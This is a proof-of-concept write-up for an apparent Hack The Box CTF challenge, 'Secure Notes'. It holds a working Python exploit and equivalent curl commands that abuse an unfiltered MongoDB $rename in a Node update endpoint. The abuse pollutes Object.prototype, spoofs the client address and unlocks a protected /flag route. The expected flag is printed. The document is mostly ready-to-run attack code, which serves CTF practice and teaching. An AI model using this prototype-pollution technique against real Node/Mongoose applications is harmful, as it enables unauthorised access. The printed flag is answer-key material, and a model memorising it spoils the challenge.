# Secure Notes :  Proof of Concept

## Target
`http://154.57.164.73:41126`

## Vulnerability
Prototype pollution via unfiltered MongoDB `$rename` in `POST /update` (`findByIdAndUpdate(noteId, req.body)`), leading to `req.connection.remoteAddress` spoofing and unauthorised access to `GET /flag`.

## Exploit (Python 3, stdlib only)
```python
import urllib.request, json, sys

TARGET = "http://154.57.164.73:41126"

def post(path, payload):
    data = json.dumps(payload).encode()
    req = urllib.request.Request(TARGET + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req) as r:
        return json.loads(r.read().decode())

def raw_get(path):
    req = urllib.request.Request(TARGET + path)
    with urllib.request.urlopen(req) as r:
        return r.status, r.read().decode()

# 1. Create a note
note = post("/create", {"title": "127.0.0.1", "content": "IPv4"})
note_id = note["_id"]
print("[+] Created note:", note_id)

# 2. Prototype pollution via $rename
post("/update", {
    "noteId": note_id,
    "$rename": {
        "title": "__proto__._peername.address",
        "content": "__proto__._peername.family"
    }
})
print("[+] Pollution payload sent (Object.prototype._peername polluted)")

# 3. Retrieve the flag
status, body = raw_get("/flag")
print(f"[+] /flag -> HTTP {status}")
print(body)

# Verify
if "HTB{" in body:
    print("[+] FLAG CAPTURED")
else:
    print("[-] Flag not found; pollution may not have taken effect")
    sys.exit(1)
```

### Equivalent curl
```bash
# 1. create note
NOTE=$(curl -s -X POST http://154.57.164.73:41126/create \
  -H 'Content-Type: application/json' -d '{"title":"127.0.0.1","content":"IPv4"}' \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['_id'])")

# 2. pollution
curl -s -X POST http://154.57.164.73:41126/update \
  -H 'Content-Type: application/json' \
  -d "{\"noteId\":\"$NOTE\",\"$rename\":{\"title\":\"__proto__._peername.address\",\"content\":\"__proto__._peername.family\"}}"

# 3. flag (raw text)
curl -s http://154.57.164.73:41126/flag
```

## Expected output
```
HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}
```

## Verification performed
- Baseline: `GET /flag` from an external client returns `403 {"Message":"Access denied"}`.
- After pollution: `GET /flag` returns `200 OK` with the flag as plain text (`Content-Type: text/html`).
- Tested against the live target on 2026-12-21.
